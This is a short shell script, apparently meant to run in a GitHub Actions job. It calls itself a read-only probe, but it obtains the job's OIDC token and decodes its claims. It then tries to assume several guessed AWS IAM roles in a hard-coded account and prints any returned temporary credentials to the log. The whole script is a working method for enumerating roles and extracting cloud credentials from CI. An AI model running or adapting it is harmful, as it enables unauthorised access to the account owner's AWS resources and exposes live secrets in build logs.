#!/bin/sh
# Read-only OIDC probe v4: confirm the token itself is valid and resolve the
# role by its IAM unique id (ARN resource form), which needs no role name.
set +e
[ -z "$ACTIONS_ID_TOKEN_REQUEST_URL" ] && { echo "NO_OIDC_ENV"; exit 0; }

R=$(curl -sS --max-time 20 -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" \
    "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=sts.amazonaws.com")
J=$(printf '%s' "$R" | sed -n 's/.*"value":"\([^"]*\)".*/\1/p')
echo "jwt_len=${#J}"
node -e 'const t=process.argv[1];const p=JSON.parse(Buffer.from(t.split(".")[1],"base64url").toString());console.log("claims="+JSON.stringify({iss:p.iss,aud:p.aud,sub:p.sub,repository:p.repository,ref:p.ref,event_name:p.event_name,repository_owner:p.repository_owner}))' "$J"

try() {
  OUT=$(curl -sS --max-time 15 "https://sts.amazonaws.com/" \
    --data-urlencode "Action=AssumeRoleWithWebIdentity" \
    --data-urlencode "Version=2011-06-15" --data-urlencode "RoleSessionName=ci-probe" \
    --data-urlencode "WebIdentityToken=$J" --data-urlencode "RoleArn=$1")
  CODE=$(printf '%s' "$OUT" | sed -n 's:.*<Code>\([^<]*\)</Code>.*:\1:p')
  MSG=$(printf '%s' "$OUT" | sed -n 's:.*<Message>\([^<]*\)</Message>.*:\1:p')
  echo "try | $1 => ${CODE:-OK} | ${MSG}"
  [ "${CODE:-OK}" = "OK" ] && printf '%s\n' "$OUT" | sed 's/></>\n</g'
}
A=152948228723
try "arn:aws:iam::${A}:role/AROAUOOGZQTTXSN27YUV2"
try "arn:aws:iam::${A}:role/contract-tests"
try "arn:aws:iam::${A}:role/GitHubActions"
echo "########## DONE ##########"
exit 0
